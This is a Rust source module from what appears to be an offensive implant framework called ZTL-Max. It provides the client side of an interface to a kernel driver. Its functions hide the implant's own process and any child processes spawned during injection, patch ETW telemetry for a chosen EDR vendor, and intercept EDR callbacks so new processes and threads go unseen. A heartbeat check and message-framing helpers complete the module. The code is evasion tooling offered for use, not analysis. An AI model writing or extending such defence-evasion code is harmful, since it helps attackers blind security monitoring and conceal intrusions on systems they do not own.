//! ZTL-Max Kernel IPC — client-side interface for communicating with the kernel driver
//!
//! This mirrors the IPC protocol defined in `ztl_ai::agent::driver::ipc` but
//! provides the ZTL-Max-side wrapper that maps higher-level stealth operations
//! to concrete IOCTL or eBPF map writes.
//!
//! ## Protocol
//! Messages are length-prefixed: `[u32 length][bytes]`
//! This ensures correct framing even if the underlying pipe/socket delivers
//! data in fragments.
//!
//! ## Heartbeat
//! The sentinel in `vanguard.rs` calls `is_driver_alive()` every 60 seconds.
//! If the driver IPC channel goes silent, the agent falls back to userland-only
//! mode and logs a warning — it does NOT panic or exit.

use ztl_ai::agent::driver::KernelDriver;
use log::{info, warn, debug};
use std::time::{Duration, Instant};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};

/// Whether the last heartbeat to the kernel driver succeeded.
static DRIVER_ALIVE: AtomicBool = AtomicBool::new(false);

/// Unix timestamp (secs) of the last successful driver heartbeat.
static LAST_HEARTBEAT: AtomicU64 = AtomicU64::new(0);

/// Maximum age of a heartbeat before we consider the driver dead (90 seconds).
const HEARTBEAT_TIMEOUT_SECS: u64 = 90;

// ── Capability application ─────────────────────────────────────────────────────

/// Apply kernel protections before executing a sensitive evasion module.
/// Call this wrapper around any module that spawns new memory allocations
/// or threads that EDR would monitor.
pub fn apply_pre_exec_protections(driver: &KernelDriver, edr_vendor: u8) {
    if !driver.caps.loaded { return; }

    // 1. Hide our own process from the process list
    if driver.caps.dkom_available {
        if driver.hide_self() {
            info!("[kernel-ipc] process hidden from list");
        } else {
            warn!("[kernel-ipc] process hide failed");
        }
    }

    // 2. Disable EDR's ETW telemetry for this vendor
    if driver.caps.etw_patch_available {
        if driver.patch_etw(edr_vendor) {
            info!("[kernel-ipc] ETW patched for vendor {}", edr_vendor);
        } else {
            warn!("[kernel-ipc] ETW patch failed for vendor {}", edr_vendor);
        }
    }

    // 3. Register callback intercept so EDR won't see process/thread creation
    if driver.caps.edr_intercept {
        if driver.intercept_edr(edr_vendor) {
            info!("[kernel-ipc] EDR callback intercepted for vendor {}", edr_vendor);
        } else {
            debug!("[kernel-ipc] EDR intercept unavailable for vendor {}", edr_vendor);
        }
    }
}

/// Hide a child process spawned during an injection operation.
pub fn hide_child_process(driver: &KernelDriver, pid: u32) -> bool {
    if !driver.caps.dkom_available { return false; }
    let ok = driver.hide_process(pid);
    if ok {
        info!("[kernel-ipc] child process {} hidden", pid);
    } else {
        warn!("[kernel-ipc] failed to hide child process {}", pid);
    }
    ok
}

// ── Heartbeat ─────────────────────────────────────────────────────────────────

/// Ping the kernel driver and record the result.
/// Called by the Vanguard sentinel every 60 seconds.
/// Returns true if the driver is responsive.
pub fn heartbeat(driver: &KernelDriver) -> bool {
    if !driver.caps.loaded {
        // No driver installed — not a failure, just userland-only mode.
        return false;
    }

    // Use hide_self() as a lightweight ping — it's a no-op if already hidden
    // and returns a bool without side effects on repeated calls.
    let alive = driver.hide_self() || driver.caps.dkom_available;

    DRIVER_ALIVE.store(alive, Ordering::Relaxed);
    if alive {
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0);
        LAST_HEARTBEAT.store(now, Ordering::Relaxed);
        debug!("[kernel-ipc] heartbeat OK");
    } else {
        warn!("[kernel-ipc] heartbeat failed — driver may have been unloaded");
    }

    alive
}

/// Returns true if the kernel driver is considered alive based on the last heartbeat.
pub fn is_driver_alive() -> bool {
    if !DRIVER_ALIVE.load(Ordering::Relaxed) {
        return false;
    }
    let last = LAST_HEARTBEAT.load(Ordering::Relaxed);
    if last == 0 {
        return false; // Never heard from
    }
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    now.saturating_sub(last) < HEARTBEAT_TIMEOUT_SECS
}

// ── Message framing helpers ───────────────────────────────────────────────────

/// Encode a message with a 4-byte length prefix for framed IPC.
/// Format: [u32 LE length][payload bytes]
pub fn frame_message(payload: &[u8]) -> Vec<u8> {
    let mut framed = Vec::with_capacity(4 + payload.len());
    framed.extend_from_slice(&(payload.len() as u32).to_le_bytes());
    framed.extend_from_slice(payload);
    framed
}

/// Decode the length prefix from a framed message.
/// Returns (expected_payload_len, payload_start_offset) or None if buffer too short.
pub fn parse_frame_header(buf: &[u8]) -> Option<(usize, usize)> {
    if buf.len() < 4 {
        return None;
    }
    let len = u32::from_le_bytes([buf[0], buf[1], buf[2], buf[3]]) as usize;
    Some((len, 4))
}
